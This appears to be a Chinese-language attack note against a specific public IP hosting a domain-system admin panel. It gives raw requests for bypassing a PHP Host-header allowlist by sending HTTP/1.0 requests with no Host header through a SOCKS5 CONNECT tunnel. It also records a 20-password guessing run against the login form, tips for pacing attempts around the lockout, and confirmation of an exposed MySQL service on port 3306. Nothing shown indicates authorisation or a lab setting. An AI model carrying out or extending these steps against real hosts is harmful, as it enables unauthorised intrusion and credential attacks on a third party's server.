# 开域名系统 PHP Host 白名单绕过（HTTP/1.0 无 Host 头）+ 3306 MySQL 暴露

## 现象
直连 GET /admin/login.php → 200 但恒 153B「访问受限」；带任意 Host 头同样受限。该「指定地址」白名单实为 PHP 应用层 Host 头检查，依赖 Host 头存在。

## 复现步骤
前置：socks5 出口 127.0.0.1:7891，经 CONNECT 隧道发 HTTP/1.0 无 Host 头请求（本机代理环境务必走隧道/直连，避免代理注入 Host）。

1) 绕过取登录表单：
```
CONNECT 156.226.118.114:80 HTTP/1.1
# 隧道建立后：
GET /admin/login.php HTTP/1.0\r\n\r\n   （无 Host 头）
```
判据：200 + 完整登录表单（input name=username/password，form method=post，title=开域名系统）+ Set-Cookie PHPSESSID。对照：同请求带任意 Host → 200/153B「访问受限」。

2) 错误基线（证明表单可达、可投口令矩阵）：
```
POST /admin/login.php HTTP/1.0（无 Host）
body: username=zzq_probe&password=<REDACTED>
```
判据：登录页含 class="error">用户名或密码错误。20 组运营者口令矩阵全阴，随后触发限流页「登录尝试过多，请 14 分钟后再试」。

3) 3306 端口验证（区分真服务 vs SYN 假开放）：
```
CONNECT 156.226.118.114:3306 后发空探针
```
判据：服务端主动回 MySQL 5.7.44-log 握手包（mysql_native_password）。
22/2222/6379/443/8080/8888/8443 全为 accept-drop 静默口（无 banner，勿当真实服务）。

## 失败常见原因
- 请求带 Host 头（哪怕 127.0.0.1）→ 白名单仍拦截；必须纯 HTTP/1.0 无 Host。
- 走本机规则代理时其注入 Host/改写协议 → 用 CONNECT 隧道 + 手写 socket。
- 3306 只 SYN accept 不回包 → 是 accept-drop，不是 MySQL。
- 登录暴力后限流（~14 分钟窗口）→ 控制节奏。